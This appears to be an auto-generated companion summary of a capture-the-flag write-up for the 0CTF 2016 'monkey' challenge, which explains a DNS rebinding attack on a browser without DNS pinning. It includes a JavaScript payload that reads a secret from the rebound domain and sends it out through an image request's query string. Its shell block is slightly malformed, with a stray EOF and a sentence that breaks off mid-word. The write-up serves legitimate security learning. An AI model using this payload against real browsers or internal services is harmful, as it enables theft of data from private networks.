# monkey

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7A1FE773F1FEA6CF`
> Repository: mzet-/ctf-writeups
> Original path: 0CTF 2016 Quals/monkey.md
> Source: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/0CTF%202016%20Quals/monkey.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 0 CTF 2016 Quals
**Difficulty:** 

## Description

Generally: browsers inherent weakness and susceptibility to DNS rebinding attacks and in particular: lack of DNS pinning countermeasure in Monkey "browser".

## Concept

Generally: browsers inherent weakness and susceptibility to DNS rebinding attacks and in particular: lack of DNS pinning countermeasure in Monkey "browser".

## Objective

Reproduce the documented solution for monkey and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation

## Tools

curl, python, file, dig

## Phases

### exploitation: Exploitation

Overview We were given a clue that Monkey will staty on visited page for 2 minutes. So to exploit it we need to: delay execution of our javascript for as long as possible (but of courese less than 2 minutes) make sure that our domain has low TTL set (60 sec for example) When Monkey will be visting our domain it will be resolved to {target_ip} IP but after 110 sec (when the js will woke up from timeout) Monkey will need to do additional DNS query (due to already expired TTL) to execute this line: xht

```bash
cat  file.html

setTimeout(function(){
        xhttp = new XMLHttpRequest();
        xhttp.open("GET", "http://x.mydomain.com:8080/secret", false);
        xhttp.send();

        resp = xhttp.responseText;

        image = new Image();
        image.src='http://{target_ip}:8080?secret=' + resp;
}, 110 * 1000);

EOF
```

## Source

- Repository: `mzet-/ctf-writeups`
- Path: `0CTF 2016 Quals/monkey.md`
- Commit: `064909ec5c7f2efd92b7d3a78744dddf7d91b8af`
- URL: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/0CTF%202016%20Quals/monkey.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
